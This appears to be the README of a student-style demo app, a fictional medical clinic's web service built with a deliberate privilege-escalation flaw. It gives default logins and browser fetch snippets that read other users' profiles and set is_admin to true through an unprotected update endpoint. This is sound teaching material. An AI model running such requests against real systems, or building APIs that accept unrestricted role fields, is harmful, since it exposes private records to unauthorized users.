# Cedar Creek Family Medicine

This project demonstrates a privilege escalation vulnerability within our backend. We themed it around a fictional small healthcare provider in middle America who isn't able to pay for strong security - thus not noticing the vulnerability. This highlights how this can affect anyone, with potentially strong damages coming from the information stored.

## Authors

- Ryan Nemeti
- Nick Smith
- Dexter Haehnichen

## Accessing the project

### Terminal Commands

On first setup, run:
- `docker compose build`
- `docker compose up`

Then, to stop the container, run:
- `docker compose down`

### Login Information

| Username | Password |
|---|---|
| admin | admin123 |
| alice | password |
| bob | password |

### Getting User Information

In order to perform the exploit, run the following:

```js
fetch("/profile/{user}", {
  headers: {
    Authorization: `Bearer ${localStorage.getItem("token")}`
  }
}).then(r => r.json()).then(console.log)
```

Then, to escalate a user to have admin permission, run the following:

```js
fetch("/users/2", {
    method: "PUT",
    headers: {
        "Content-Type": "application/json",
        Authorization: `Bearer ${localStorage.getItem("token")}`
    },
    body: JSON.stringify({
        full_name: "Alice Johnson",
        email: "alice@email.com",
        is_admin: true
    })
})
.then(r => r.json())
.then(console.log);
```

## Vulnerability notes:

This vulnerability works because the API accepts edits to all three database fields for the user, those being:
- name
- email
- is_admin

Despite the frontend UI not displaying any option to change the is_admin field (for obvious reasons), it was never
actually fixed in the API, allowing it to be changed by the user with a little bit of JS.

Vulnerabilities can be found in schemas.py and main.py.